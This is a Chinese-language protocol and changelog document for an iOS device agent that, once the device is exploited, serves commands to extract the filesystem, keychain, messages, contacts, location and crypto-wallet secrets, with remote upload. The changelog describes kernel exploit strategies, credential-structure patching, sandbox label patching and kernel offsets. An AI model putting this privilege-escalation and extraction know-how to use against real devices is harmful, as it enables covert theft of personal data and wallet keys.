# libappcore 通信协议文档

> 基于 libappcore.dylib 逆向还原的通信协议

## 一、本地服务器协议（电脑端 ↔ 设备）

### 1.1 连接建立

```
设备端: 启动 TCP 服务器，监听端口 (动态分配，默认 1337)
设备端日志: "Running server on port %u"
设备端日志: "Waiting for connection on port %u"

电脑端: TCP 连接到 设备IP:端口
```

### 1.2 命令格式

```
客户端发送:
  +----------+----------+
  | command  | '\n'     |   命令名称 (ASCII)
  +----------+----------+
  | args     | '\n'     |   命令参数 (ASCII, 可选)
  +----------+----------+

设备端日志: "Read command from client: %@"
```

如果命令读取失败:
- 设备端日志: "Failed to read command from client, cannot start session."
- 设备端关闭连接

如果参数读取失败:
- 设备端日志: "Failed to read command arguments from client, cannot start session."
- 设备端关闭连接

如果设备未提权:
- 设备端日志: "Device not exploited, cannot start session."
- 设备端关闭连接

### 1.3 支持的命令

共 12 个，与 `src/server/AcqViewCntrlr.mm` 的 `ServerIsCmdSupported:`（`NSSet`，:346）及命令行分发（:297–:329）逐项对应。

| 命令 | 参数 | 返回数据 | 说明 |
|------|------|----------|------|
| `filesystem` | 目标路径 (如 `/`) | tar.gz 二进制流 | 文件系统提取 |
| `keychain` | 无 | XML 文本 | 钥匙串提取 |
| `metadata` | 无 | JSON 文本 | 设备元数据 |
| `status` | 无 | 纯文本 (`exploited` / `not_exploited`) + 空格 + `offsets=<usable>/19` + 空格 + `sample=<hits>/80` + 空格 + `runtime=<0|1>` + 空格 + `samplegroups=<resolved>/27` | 设备状态 + 已解析偏移项数 + 是否需运行时解析 + 样本结构分组命中组数 |
| `version` | 无 | 纯文本 (`2.6.1`) + 空格 + `offsets=<usable>/19` + 空格 + `sample=<hits>/80` + 空格 + `runtime=<0|1>` + 空格 + `samplegroups=<resolved>/27` | Agent 版本 + 已解析偏移项数 + 是否需运行时解析 + 样本结构分组命中组数 |
| `upload` | 上传类型 (可选) | JSON 文本 | 触发远程上传到服务器 |
| `memo` | 无 | XML 文本 | 备忘录提取 |
| `sms` | 无 | XML 文本 | 短信提取 |
| `contacts` | 无 | VCF 文本 | 通讯录提取 |
| `location` | 无 | JSON 文本 | 位置历史 |
| `wallet` | 无 | JSON 文本 | 加密货币钱包 |
| `walletkc` | 无 | XML 文本（失败时 JSON `{"status":"error",...}`） | 定向钱包钥匙串（`WalletKeychainExtractor::Extract`） |

> `walletkc` 是扩展示意命令（代码注释「全部 11 个命令 + walletkc 扩展」），不在旧版文档里，本轮补入。

**`status` / `version` 后缀四段按 iOS 主版本的取值**（`VersionedOffsetProvider::SelectOffsetTable`）：

| iOS 主版本 | 偏移源 | `offsets=<usable>/19` | `sample=<hits>/80` | `runtime=<0|1>` | `samplegroups=<resolved>/27` |
|---|---|---|---|---|---|
| 11–16 | 硬编码表（19 个字段偏移全非 0） | `19/19` | `0/80`（无样本 off_* 落盘） | `0` | `0/27` |
| 17 / 18 / 26 | `OffsetProviderRuntimeXpf` 占位表（全 0，待 libxpf patchfinder 填充） | `0/19` | `0/80` | `1` | `0/27` |

> `sim/linux_simulator.py` 用 `--profile <iOS 主版本>` 复现该对照：
> `serve|selftest --profile 17.4` → `offsets=0/19 sample=0/80 runtime=1 samplegroups=0/27`；
> 缺省 / `--profile 15` → `offsets=19/19 sample=0/80 runtime=0 samplegroups=0/27`（第 28 轮）。
>
> 第 36 轮：`status` / `version` 末尾再追加 `samplegroups=<resolved>/27` —— 27 个样本结构分组
> （`kernel::SampleStructGroups`：thread / proc / proc_ro / ucred / task / … / label，共 27 组）里
> 「至少有一项 `SampleFieldFound` 命中」的组数（`kernel::KernelStructAccessor::SampleGroupResolvedCount()`，
> `AcqViewCntrlr.sampleGroupResolved`）。硬编码档与 RuntimeXpf 档都没有样本 `off_*` 落盘 → 两档均为 `0/27`；
> 有样本时（如 17/18/26 经 `UserOffsetStore` 落盘）该值按实际命中组数据报。
> `sim` 的 `OFFSET_PROFILE_TABLE` 每项由 5 元组扩成 6 元组 `(usable, total, sample_hits, sample_total, runtime, sample_groups_resolved)`，
> 两档的第 6 项均为 0。
>
> 第 32 轮：`metadata` 的 `os_version` / `os_build` 也按同一 `--profile` 主版本取值
> （`resolve_os_profile` → `OS_VERSION_TABLE`）：缺省 / `15` → `os_version=15.4.1` + `os_build=19E258`；
> `--profile 17.4` → `os_version=17.4` + `os_build=21E219`；`18` → `18.2` / `22C152`；`26` → `26.0` / `23A344`；
> 11–14 / 16 各有一条（见 `OS_VERSION_TABLE`）；未知主版本同 `offsets` 表回落 `15` 档。
> `metadata` 的 8 个字段契约不变（`product` / `hardware` / `os_version` / `os_build` / `udid` / `serial` /
> `device_name` / `locale` / `timezone` / `jailbroken_paths` / `exploited` / `sim_root`）。
>
> 第 34 轮：`metadata` 的 `product` / `hardware` 也按同一 `--profile` 主版本取值（`resolve_device_profile` →
> `DEVICE_PROFILE_TABLE`，hardware 取 api.appledb.dev 的 board 首项）：缺省 / `15` → `iPhone13,4` / `D54pAP`；
> `16` → `iPhone14,2` / `D63AP`；`17` → `iPhone15,2` / `D73AP`；`18` → `iPhone15,4` / `D37AP`；
> `26` → `iPhone16,1` / `D83AP`；11–14 各一条（见 `DEVICE_PROFILE_TABLE`）；未知主版本同 `offsets` 表回落 `15` 档。
> 注：默认档 `hardware` 原为 `D74AP`（api.appledb.dev 显示属 `iPhone15,3` iPhone 14 Pro Max），本轮按 iPhone13,4 的 board 校正为 `D54pAP`。
>
> 第 37 轮：`metadata` 的 udid / serial 也按同一 `--profile` 主版本取值（`resolve_udid_serial` →
> `UDID_SERIAL_TABLE`，每项 `(udid, serial)`）：缺省 / `15` → `00008101-001A2B3C4D5E6F70` / `F2LZX0ABCDEF`
> （保留原恒定值，兼容既有断言）；`17` → `00008110-0017A2B3C4D5E6FC` / `F2LXK0AB17A7`；
> `18` → `00008120-0018A2B3C4D5E6FD` / `F2LXK0AB18A8`；`26` → `00008130-0026A2B3C4D5E6FE` / `F2LXK0AB26A9`；
> 11–14 / 16 各一条（见 `UDID_SERIAL_TABLE`）；未知主版本同 `offsets` 表回落 `15` 档。
> `udid` 形态为 `8-16` 位大写 hex（`00008101-001A2B3C4D5E6F70`），`serial` 为 12 位字母数字；9 档互不重复。
> 另提供 `resolve_udid(profile)` / `resolve_serial(profile)` 两个单值取值函数。
>
> 第 38 轮：`metadata` 的 `device_name` 也按同一 `--profile` 主版本取值（`resolve_device_name` →
> `DEVICE_NAME_TABLE`，与 `DEVICE_PROFILE_TABLE` 的 product 一一对应）：缺省 / `15` → `iPhone 12 Pro Max`；
> `16` → `iPhone 13 Pro`；`17` → `iPhone 14 Pro`；`18` → `iPhone 15`；`26` → `iPhone 15 Pro`；
> 11–14 各一条（见 `DEVICE_NAME_TABLE`）；未知主版本同 `offsets` 表回落 `15` 档。
> 9 档机型名互不重复；原恒定值 `"iPhone"` 已移除。
>
> 第 39 轮（实现收口，不改协议输出）：`status` / `version` 四段后缀的 4 项取值
> （`usableOffsetFields` / `sampleOffsetHits` / `runtimeResolve` / `sampleGroupResolved`）原先在
> `Sploit` 与 `RefreshOffsetSummary` 各写一份 4 行赋值，本轮抽成 `AcqViewCntrlr` 类扩展方法
> `- (void)ApplyOffsetCountersFromAccessor:(kernel::KernelStructAccessor*)acc;`
> （`if (!acc) return;` 空指针保护；取 `acc->UsableFieldCount()` / `acc->SampleOffsetCount()` /
> `acc->RequiresRuntimeResolve() ? 1 : 0` / `acc->SampleGroupResolvedCount()`），两处改为
> `[self ApplyOffsetCountersFromAccessor:&acc];` 一行调用。输出格式串与字段语义不变。
>
> 第 40 轮（实现收口，不改协议输出）：`KernelStructAccessor::ReadSampleGroupU64` 与
> `ReadSampleGroupU32` 两处「按 `group.count` 截断 / 判空 `out_values` 与 `out_found` / 按组内
> `g->indices[i]` 遍历累加成功数」的骨架完全同构，本轮抽成匿名命名空间模板
> `template <typename T, typename ReadFn> int ReadSampleGroupImpl(const SampleStructGroup* g,
> int max_count, ReadFn read_fn, T* out_values, bool* out_found)`；两个成员函数只保留
> `struct_name == nullptr || max_count <= 0` 守卫 + `FindSampleStructGroup` 查组 + 传
> `ReadSampleU64` / `ReadSampleU32` 的 lambda（`[this, base](int idx, V* v) { return ReadSampleXX(base, idx, v); }`）
> 调模板。语义与返回值逐项不变（`g == nullptr` → 0、截断到 `min(group.count, max_count)`、
> 失败槽写 0 / false、返回成功个数）。
>
> 第 41 轮（实现收口，不改协议输出）：① `KernelStructAccessor::ReadU32` / `ReadU64` /
> `ReadSampleU64` / `ReadSampleU32` 四个按偏移读（`out == nullptr || off == 0 || base == 0` 早退 +
> `ReadBytes(km_, base + off, &v, sizeof(v))`）与 `WriteU32` / `WriteU64` 两个按偏移写抽成
> 匿名命名空间模板 `template <typename T> bool ReadAtOffset(IKernelMemory* km, uint64_t base,
> uint64_t off, T* out)` / `WriteAtOffset(IKernelMemory* km, uint64_t base, uint64_t off, T val)`；
> ② `SampleGroupResolved` 与 `SampleGroupResolvedCount` 的「组内 `SampleFieldFound` 命中计数」
> 循环抽成 `int CountResolvedInGroup(const SampleStructGroup* g, const IOffsetProvider* off)`
> （`g/off == nullptr` → 0；`idx >= 0 && idx < 80` 守卫；`i < g->count` 遍历 `g->indices[i]`）。
> 语义与返回值逐项不变。
>
> 第 42 轮（实现收口，不改协议输出）：`sim/linux_simulator.py` 的 5 个表驱动取值函数
> （`offset_profile_values` / `resolve_os_profile` / `resolve_device_profile` / `resolve_udid_serial` /
> `resolve_device_name`）原先各自写 `XXX_TABLE[resolve_offset_profile(profile)]`，本轮统一收口到
> `def _lookup(table, profile=None): return table[resolve_offset_profile(profile)]`，各函数改为
> `return _lookup(XXX_TABLE, profile)`。`profile` 归一规则（`iOS` 前缀剥离 / 取主版本 / 未命中回落
> 默认 `"15"`）与各表取值、metadata/status/version 输出逐项不变。
>
> 第 43 轮（实现收口，不改协议输出）：`permissions::KernelUcredStealer` 的
> `BackupUcred` / `RestoreUcred` / `PatchUID` 三处 accessor 分支原先各写 4 行同名 getter/setter
> 调用（`acc.UcredUID/UcredRUID/UcredSVUID/UcredGID` 与 `acc.SetUcredUID/SetUcredRUID/SetUcredSVUID/SetUcredGID`）；
> 本轮抽成匿名命名空间字段表 `const UcredIdField kUcredIdFields[4]`（成员函数指针 get/set 各 4 项）+
> 两个共享骨架 `int BackupUcredIdFields(const kernel::KernelStructAccessor& acc, uint64_t ucred, uint32_t io[4])`
> （`ucred == 0` → 0；读成功才覆盖对应槽，返回成功个数）与
> `bool WriteUcredIdFields(const kernel::KernelStructAccessor& acc, uint64_t ucred, const uint32_t in[4])`
> （`ucred == 0` → false；4 个 setter 全都尝试，全部成功才 true）。语义与返回值逐项不变。
>
> 第 44 轮（实现收口，不改协议输出）：`kernel::KernelStructAccessor` 的 18 个单字段读
> （`ProcPid` / `ProcProcRO` / `ProcListNext` / `ProcROUcred` / `ProcROTask` / `UcredUID` / `UcredRUID` /
> `UcredSVUID` / `UcredGID` / `UcredLabelSandbox` / `UcredLabelAMFI` / `TaskItkSpace` / `TaskVMMap` /
> `IpcPortKObject` / `IpcPortRights` / `IpcPortNSRequests` / `VMMapHdr` / `VMMapEntryLink`）与 6 个单字段写
> （`SetUcredUID` / `SetUcredGID` / `SetUcredRUID` / `SetUcredSVUID` / `SetLabelSandbox` / `SetLabelAMFI`）
> 原先各自写 `if (off_ == nullptr) return false; return ReadU32(base, off_->X(), out);`（或 U64 / Write），
> 本轮抽成匿名命名空间两个模板：
> `template <typename T> bool ReadFieldAt(IKernelMemory* km, const IOffsetProvider* off, uint64_t base,
> uint32_t (IOffsetProvider::*getter)() const, T* out)`、
> `template <typename T> bool WriteFieldAt(IKernelMemory* km, const IOffsetProvider* off, uint64_t base,
> uint32_t (IOffsetProvider::*getter)() const, T val)`（`off == nullptr || getter == nullptr` → false；
> 偏移取 `(off->*getter)()` 后转发到第 41 轮的 `ReadAtOffset<T>` / `WriteAtOffset<T>`，偏移 0 / base 0
> 的早退仍在模板内）。24 个成员函数改为单行转发（`&IOffsetProvider::X` 成员函数指针），
> 数组型的 `UcredGroups` / `SetUcredGroups` 仍走 `ReadBytes` / `WriteBytes` 连续读写，未并入。
> 语义与返回值逐项不变。
>
> 第 45 轮（实现收口，不改协议输出）：① `KernelStructAccessor::ReadU64Abs` / `ReadU32Abs` 原先各自写
> `if (out == nullptr || addr == 0) return false; T v = 0; if (!ReadBytes(km_, addr, &v, sizeof(v)))
> return false; *out = v; return true;`，本轮抽成匿名命名空间模板
> `template <typename T> bool ReadAbsAt(IKernelMemory* km, uint64_t addr, T* out)`
> （`out == nullptr || addr == 0` → false，先读临时量再回写 `*out`，读失败不污染 `*out`）；
> ② `SampleOffsetForName` / `ReadSampleNamedU64` / `ReadSampleNamedU32` 原先各自写
> `if (offset_key == nullptr) return 0/false;` + `SampleIndexForName(offset_key)`，本轮抽成
> `int NamedSampleIndex(const char* offset_key)`（`offset_key == nullptr` → -1；否则
> `SampleIndexForName(offset_key)`），三个方法改为直接 `NamedSampleIndex(offset_key)` 转发
> （`SampleOffset` 有 `idx < 0` 守卫、`ReadAtOffset` 有偏移 0 早退，nullptr 语义不变）。
> 语义与返回值逐项不变。
>
> 第 46 轮（实现收口，不改协议输出）：`permissions::KernelUcredStealer` 的
> `BackupLabel` / `PatchLabel` / `RestoreLabel` 三处 accessor 分支原先各写 2 行同名 getter/setter 调用
> （`acc.UcredLabelSandbox/UcredLabelAMFI` 与 `acc.SetLabelSandbox/SetLabelAMFI`，均为 uint64_t）；
> 本轮抽成匿名命名空间字段表 `const UcredLabelField kUcredLabelFields[2]`（成员函数指针 get/set 各 2 项）+
> 两个共享骨架 `int BackupLabelFields(const kernel::KernelStructAccessor& acc, uint64_t ucred, uint64_t io[2])`
> （`ucred == 0` → 0；读成功才覆盖对应槽，返回成功个数）与
> `bool WriteLabelFields(const kernel::KernelStructAccessor& acc, uint64_t ucred, const uint64_t in[2])`
> （`ucred == 0` → false；2 个 setter 全都尝试，全部成功才 true）。`BackupLabel` 的
> `label_backed_ = ok_s || ok_a` 改为 `label_backed_ = n > 0`（等价）。语义与返回值逐项不变。
>
> 第 47 轮（实现收口，不改协议输出）：`KernelStructAccessor` 的 3 个字段级入口
> （`SampleOffsetForField` / `ReadSampleFieldU64` / `ReadSampleFieldU32`）原先各自写
> `int idx = SampleIndexForField(field_index); if (idx < 0) return 0/false;`，本轮把「19 字段下标 →
> 80 表下标」抽成匿名命名空间 `int FieldSampleIndex(int field_index)`（直接转 `SampleIndexForField`，
> 其自身对 `field_index < 0 / >= 19` / 无同名键 返回 -1），三个方法改为直接传
> `FieldSampleIndex(field_index)`：`SampleOffset(-1) == 0`（`idx < 0` 守卫）→ `SampleOffsetForField`
> 返回 0；`ReadSampleU64/ReadSampleU32(base, -1, out)` → 偏移 0 → `ReadAtOffset` 早退 false。
> `SampleFieldResolved` 保留 `idx < 0 || idx >= 80` 的原守卫（语义不同，未并入）。语义与返回值逐项不变。
>
> 第 48 轮（实现收口，不改协议输出）：`SampleStructGroupForName` / `SampleStructGroupForField`
> 原先各自内联同一段「按 80 表下标找所属 27 组」的双层循环（`int idx = ...; if (idx < 0) return nullptr;
> for (int g = 0; g < kGroupCount; g++) for (int j = 0; j < kGroups[g].count; j++)
> if (kGroups[g].indices[j] == idx) return &kGroups[g]; return nullptr;`），本轮抽成
> `SampleStructGroups.cpp` 匿名命名空间 `const SampleStructGroup* GroupContainingIndex(int idx)`
> （`idx < 0` → nullptr；按 `kGroups[g].indices[j] == idx` 命中返回组指针；无命中 → nullptr）。
> 两个公开函数改为单行转发：`GroupContainingIndex(SampleIndexForName(offset_key))` 与
> `GroupContainingIndex(SampleIndexForField(field_index))`（`SampleIndexForName` / `SampleIndexForField`
> 对 nullptr / 越界 / 未知名本就返回 -1，命中 `idx < 0` 分支 → nullptr，语义与返回值逐项不变）。
>
> 第 49 轮（实现收口，不改协议输出）：`KernelStructAccessor::UsableFieldCount()` 原先内联 19 个
> getter 直调（`const uint32_t vals[19] = { off_->ProcProcRO(), off_->ProcROUcred(), ... };`
> `for (int i = 0; i < 19; i++) if (vals[i] != 0) n++;`），本轮把 19 个偏移 getter 抽成
> `KernelStructAccessor.cpp` 匿名命名空间成员函数指针表：
> `typedef uint32_t (IOffsetProvider::*FieldOffsetGetter)() const;`
> `const FieldOffsetGetter kFieldOffsetGetters[19] = { &IOffsetProvider::ProcProcRO, ...,
> &IOffsetProvider::VMMapEntryLink };`（顺序 == `IOffsetProvider.h` 19 个 uint32_t getter 声明序
> == `XpfOffsetField` 序）。`UsableFieldCount()` 改为 `if (off_ == nullptr) return 0;` +
> `for (int i = 0; i < 19; i++) if ((off_->*(kFieldOffsetGetters[i]))() != 0) n++;`。
> `off_ == nullptr` 守卫与「非 0 计数」口径不变；语义与返回值逐项不变。
>
> 第 50 轮（实现收口，不改协议输出）：`KernelStructAccessor::UcredGroups` / `SetUcredGroups`
> （cr_groups 连续读/写，count 上限 16）原先各自写
> `if (off_ == nullptr || out/groups == nullptr || count <= 0 || count > 16) return false;
> uint32_t off = off_->UcredGroups(); if (off == 0 || ucred == 0) return false;`，本轮把
> `off == nullptr / count 不在 (0,16] / ucred == 0` 三个守卫 + `off->UcredGroups()` 取偏移
> 抽成 `KernelStructAccessor.cpp` 匿名命名空间
> `inline uint32_t UcredGroupsOffsetFor(const IOffsetProvider* off, uint64_t ucred, int count)`
> （任一条件不满足 → 0；否则返回 `off->UcredGroups()`）。两个函数改为
> `if (out/groups == nullptr) return false; uint32_t off = UcredGroupsOffsetFor(off_, ucred, count);
> if (off == 0) return false; return ReadBytes/WriteBytes(km_, ucred + off, ...);`。
> 空指针判定先后次序略调（纯判定、无副作用），返回值与读写行为逐项不变。
>
> 第 51 轮（实现收口，不改协议输出）：`KernelStructAccessor::SampleFieldResolved` 原先写
> `int idx = SampleIndexForField(field_index); if (idx < 0 || idx >= 80) return 0;`，本轮改为
> `int idx = FieldSampleIndex(field_index); if (idx < 0) return 0;`（与第 47 轮三个字段级入口同走
> `FieldSampleIndex`）。`SampleIndexForField` 只返回 -1 或 0..79（`SampleIndexForField` 越界 →
> -1；`SampleIndexForName` 上限 = 80 项），`idx >= 80` 恒假，去掉等价。`off_ == nullptr` 守卫与
> `SampleFieldFound(idx) ? 1 : 0` 口径不变；语义与返回值逐项不变。
>
> 第 52 轮（实现收口，不改协议输出）：① `KernelStructAccessor::ReadSampleU64` / `ReadSampleU32` 原先写
> `if (out == nullptr || base == 0) return false; return ReadAtOffset<T>(km_, base, SampleOffset(idx), out);`，
> 前置守卫与 `ReadAtOffset<T>` 内 `if (out == nullptr || off == 0 || base == 0) return false;` 重复，
> 本轮去掉冗余前置判断，两函数改为单行转发（`SampleOffset(idx)` 为纯 const 读、无副作用，
> out/base 空判与偏移 0 / 未命中仍由模板与 `SampleOffset` 保证）；② 给第 49 轮的
> `kFieldOffsetGetters[19]` 补编译期表长约束
> `static_assert(sizeof(kFieldOffsetGetters) / sizeof(kFieldOffsetGetters[0]) == 19,
> "kFieldOffsetGetters must have 19 entries (IOffsetProvider 19 offset getters)");`
> （与 `TotalFieldCount() == 19` / IOffsetProvider 19 个偏移 getter 对齐，差 1 项即编译失败）。
> 语义与返回值逐项不变。
>
> 第 53 轮（实现收口，不改协议输出）：`VersionedOffsetProvider.cpp` 原 5 个静态偏移表类
> （`OffsetProvideriOS12` / `13` / `14` / `15` / `16`，各 19 个单行 getter，共 95 个重复定义）
> 收口为单表 `kIosOffsetTables[]`（5 项，字段顺序 == IOffsetProvider 19 个虚函数声明顺序）
> + 单一 provider 类 `OffsetProviderStatic`（构造取 `const IosOffsetTable&`，19 个 getter 转发
> `t_.<field>`，`KernelTextBase/Allproc/KernelSlide` 仍返回 0，`MajorVersion`/`VersionString`
> 走 `t_.major` / `t_.label`）；`SelectOffsetTable` 的 12/13/14/15/16 五个 switch 分支改为
> `IosTableForMajor(major_version)` 查表，17/18/26 的 `case` 与 RuntimeXpf 分支原样保留；
> 新增 `static_assert(sizeof(kIosOffsetTables) / sizeof(kIosOffsetTables[0]) == 5, ...)`；
> `VersionedOffsetProvider.h` 删掉五个已无定义的前向声明（类现在匿名命名空间内）。
> 逐项数值与 `MajorVersion()/VersionString()` 返回值完全不变，对外协议输出不变。
>
> 第 54 轮（实现收口，不改协议输出）：`src/exploit/DopamineStrategies.cpp` 的 7 个策略子类
> `IsViable()` 原都是「版本/flavor 判定 → `file_exists(<字面量 framework 路径>)`」两段重复，
> 抽成匿名命名空间的 `FlavorViable(flavor, path)`（`flavor_supported_now(flavor)` 通过后
> `file_exists(path)`）与 `RangeViable(start, end, path)`（`VersionInRange(ios_version_string(),
> start, end)` 通过后 `file_exists(path)`）两条 helper；7 个子类各改成一行转发（判定参数逐个照原：
> Kfd `RangeViable("15.0","16.6.1")`、BadRecovery `RangeViable("15.0","15.8.6")`、WeightBufs
> `FlavorViable("weightBufs")`、MulticastBytecopy `FlavorViable("multicast_bytecopy")`、DmaFail
> `FlavorViable("dmaFail")`、Xpf `FlavorViable("xpf")`、Momentarius `FlavorViable("momentarius")`），
> `file_exists` 的实参由字面量改为 `FrameworkPath()`（返回值即该字面量）。Kfd 原式
> `DynLibStrategy::IsViable() || file_exists(path)` 中基类分支 = `major∈[15,16] && file_exists(path)`
> （dladdr 兜底分支恒 false），而 `VersionInRange("15.0","16.6.1")` 已把 major 限定在 15/16，
> 故与旧式逐项等价。新增 `tests/test_dopamine_strategies.py`（80 断言，源码级对拍，
> 含反向断言：子类 `IsViable` 体内不得再直调 `file_exists` / `VersionInRange` / 硬编码路径）。
> 判定结果与对外行为不变。
>
> 第 55 轮（实现收口，不改协议输出）：4 个 .cpp 里 10 处 `DoExploit` / `Run` 入口原先都写
> `if (!out_result) return false; memset(out_result, 0, sizeof(ExploitResult));`（DopamineStrategies
> 那处是 `sizeof(*out_result)`，等价），本轮在 `include/exploit/IExploitStrategy.h` 的 `ExploitResult`
> 定义之后新增 `inline bool BeginExploit(ExploitResult* out_result)`（空指针 → false；否则
> `memset(out_result, 0, sizeof(ExploitResult))` 并 `return true;`），并给头文件补 `#include <cstring>`。
> 10 处入口（OtherExploitStrategies 7 个 `DoExploit` + SockPortStrategy::DoExploit +
> TimeWasteExploit::Run + DynLibStrategy::DoExploit）统一改成函数体第一条语句
> `if (!BeginExploit(out_result)) return false;`。空指针语义与清零范围逐项不变（`sizeof(ExploitResult)`
> 与 `sizeof(*out_result)` 对指针解引用取型结果相同），对外协议输出不变。新增
> `tests/test_exploit_result_init.py`（53 断言：头文件形态 + 10 处入口逐一定位 + 反向断言 +
> Linux 探针真编译真跑 BeginExploit 两条语义）。
>
> 第 56 轮（实现收口，不改协议输出）：`src/exploit/PostExploit.cpp` 的
> `PostExploit::LoadOffsetsForVersion(int ios_major)` 原为三段 `switch (ios_major)`（`case 14:` /
> `case 15:` / `case 16: default:`，每段 8 个 `offsets_` 字段硬编码赋值）。本轮在 `namespace exploit`
> 内新增匿名命名空间：`struct PostExploitOffsetRow { int ios_major; uint64_t task_itk_space;
> task_proc; proc_ucred; proc_pid; ucred_svuid; ucred_svgid; allproc_offset; kernel_task_offset; }`
> （字段序 == `KernelOffsets` 8 字段序）、`const PostExploitOffsetRow kPostExploitOffsets[]`
> （3 行：iOS 14 = 0x300/0x408/0x1d0/0x68/0x18/0x20/0x4b13e0/0x4b14e0；iOS 15 =
> 0x308/0x410/0x1e8/0x68/0x18/0x20/0x5282a0/0x5283a0；iOS 16 = 0x310/0x418/0x1f0/0x68/0x18/0x20/
> 0x5a01a0/0x5a02a0，数值逐项照原）+ 表长 `static_assert(== 3)` + `PostExploitOffsetRowFor(int)`
> 线性查表、未命中返回 `kPostExploitOffsets[2]`（与原 `default:` 语义等价：非 14/15 一律按 16 的
> 偏移）。`LoadOffsetsForVersion` 体内改为查行后 8 个 `offsets_.<f> = row.<f>;`，`hw.machine` 读取与
> 三条提示 printf 保留。新增 `tests/test_post_exploit_offsets.py`（45 断言：字段序对拍 KernelOffsets +
> 三行数值 oracle 逐项 + static_assert + 查表函数形态 + 函数体 8 项赋值 + 反向断言 `switch (ios_major)`/
> `case 14/15/16`/十六进制字面量已清 + Linux 探针抽原文真编译真跑 14/15/16 命中与 13/0/17/18/26/-1/100
> 回落 16 行）。对外协议输出不变。
>
> 第 57 轮（实现收口，不改协议输出）：`src/exploit/OtherExploitStrategies.cpp` 的 7 个策略
> `IsViable()` 原都是两行 `int major = detect_ios_major(); return major >= X && major <= Y;`
> （CicutaVirosa / DarkSword 为 `major == 14` / `major == 16`）。本轮在 `detect_ios_major()` 之后新增
> `static bool MajorRange(int min_major, int max_major)`（内部 `int major = detect_ios_major();
> return major >= min_major && major <= max_major;`），7 处 `IsViable` 各改成一行转发：TimeWaste
> `MajorRange(14, 15)`、StreetRace `(13, 15)`、BusySchedule `(14, 15)`、CicutaVirosa `(14, 14)`
> （保留 `// iOS 14.0 - 14.3` 注释）、DanglingJoin `(14, 16)`、MadVM `(15, 16)`、DarkSword `(16, 16)`
> （单版本判等即 min==max）。新增 `tests/test_other_exploit_viable.py`（44 断言：helper 形态 +
> detect_ios_major 未改坏 + 7 区间 oracle 逐项 + 反向断言 IsViable 体内不再直调 detect_ios_major 与
> major 比较 + 剥注释后全文件 `detect_ios_major();` 调用只剩 1 处 + Linux 探针抽 MajorRange 原文
> 配 stub 真编译真跑，枚举 major 0..26 对 7 组区间逐点比对）。判定逻辑与对外协议输出不变。
>
> 第 58 轮（实现收口，不改协议输出）：`src/kernel/UserOffsetStore.cpp` 两处收口。
> ① 新增 `static void FormatKey(const char* key, char* out, size_t out_size)`（体内
> `snprintf(out, out_size, "%s%s", UserOffsetStore::KeyPrefix(), key);`），`Load` / `Save` / `Remove`
> 三处重复的 `char full_key[256]; snprintf(full_key, sizeof(full_key), "%s%s", KeyPrefix(), key);`
> 改走 `FormatKey(key, full_key, sizeof(full_key));`（调用方均已判 key 非空）。
> ② 新增 `LoadOneRaw(name, field, has_flag, hit)`（`uint64_t v = 0;` → `*has_flag = LoadRaw(name, &v, 0);`
> → `*field = v;` → `if (*has_flag) (*hit)++;`）与 `SaveOneRaw(name, value, has_flag, saved)`
> （`if (has_flag && SaveRaw(name, value)) (*saved)++;`），把 `LoadLaraGlobals`(6) / `LoadExtraGlobals`(4)
> 共 10 段、`SaveLaraGlobals`(6) / `SaveExtraGlobals`(4) 共 10 段同形重复改成逐项 helper 调用，
> 名字下标与字段对逐项照原（kLaraGlobalNames[0..5] → kernprocoff/allprocoff/rootvnodeoff/
> kernproc_size/mac_proc_enforce_off/t1sz_boot；kExtraGlobalNames[0..3] → t1sz_boot/smr_base/
> sizeof_ipc_entry/pac_mask）。新增 `tests/test_user_offset_store_refactor.py`（59 断言：helper 形态 +
> 三处入口走 FormatKey + 反向断言无 snprintf(full_key)/KeyPrefix() + 4 个全局键函数逐项 helper 调用 +
> 反向断言无 LoadRaw/SaveRaw 直调 + Linux 探针真编译真跑 UserOffsetStore.cpp：文件内容带
> lara.offset. 前缀、Save/Load/Remove/Has、6 项全量与部分 has 往返、4 项往返、nullptr 守卫）。
> 读写语义与对外协议输出不变。
>
> 第 59 轮（实现收口，不改协议输出）：`src/permissions/MacDirtyCowPatcher.cpp` 两处收口。
> ① 新增 `static kern_return_t remap_entry(vm_address_t* e0, vm_size_t obj_size, mach_port_t mem_entry,
> vm_prot_t prot)`（体内 `return vm_map(mach_task_self(), e0, obj_size, 0, VM_FLAGS_FIXED |
> VM_FLAGS_OVERWRITE, mem_entry, 0, FALSE, prot, prot, VM_INHERIT_DEFAULT);`），把 3 处仅 mem_entry
> 与保护位不同的同形 `vm_map(...)` 调用收口：`switcheroo_thread` 的 RW 切换（`ctx->mem_entry_rw` +
> `VM_PROT_READ|VM_PROT_WRITE`）/ RO 切换（`ctx->mem_entry_ro` + `VM_PROT_READ`）各 1 处、
> `OverwriteReadOnlyPage` 第二页只读目标映射（`ctx.e0 = e2_fixed + ctx.obj_size` 之后，
> `ctx.mem_entry_ro` + `VM_PROT_READ`）1 处；全文件 `vm_map(` 只剩 helper 内 1 处。
> ② 新增 `static void release_race_context(RaceContext& ctx, vm_address_t e5, bool has_ro, bool has_rw)`
> （`if (has_rw) mach_port_deallocate(mach_task_self(), ctx.mem_entry_rw); if (has_ro)
> mach_port_deallocate(mach_task_self(), ctx.mem_entry_ro); if (e5) vm_deallocate(mach_task_self(), e5,
> ctx.obj_size);`，顺序固定 rw → ro → e5），把 `OverwriteReadOnlyPage` 4 个失败返回点 + 收尾清理的
> 重复释放收口：RO entry 失败 → `(ctx, e5, false, false)`；`vm_allocate tmp` 失败 → `(ctx, e5, true, false)`；
> RW entry 失败（先保留 `vm_deallocate(tmp_addr)`）→ `(ctx, e5, true, false)`；`pthread_create` 失败 →
> `(ctx, e5, true, true)`；收尾 → `(ctx, e5, true, true)`。全文件 `mach_port_deallocate` 只剩 helper 内 2 处。
> 新增 `tests/test_macdirtycow_helpers.py`（77 断言：两 helper 签名与体内形态 + `vm_map` 11 个实参逐项 +
> 释放顺序 rw→ro→e5 + 全文件 `vm_map(`/`mach_port_deallocate(` 计数 + `switcheroo_thread` 2 处 /
> `OverwriteReadOnlyPage` 1 处 `remap_entry(` + 5 处 `release_race_context(` 各 flag 组合与 printf 配对 +
> 反向断言 OverwriteReadOnlyPage 内无直调 + tmp_addr/e2/e2_fixed 释放数照原 + Linux 探针抽两 helper 原文
> 配 Mach stub 真编译真跑：vm_map 11 实参（flags/object/prot 三重）与 4 种 (has_ro,has_rw) 组合 +
> e5==0 / 全 false 序列）。漏洞利用语义与对外协议输出不变。
>
> 第 60 轮（实现收口，不改协议输出）：`src/permissions/KernelUcredStealer.cpp` 旧路径（`SetUseAccessor(false)`
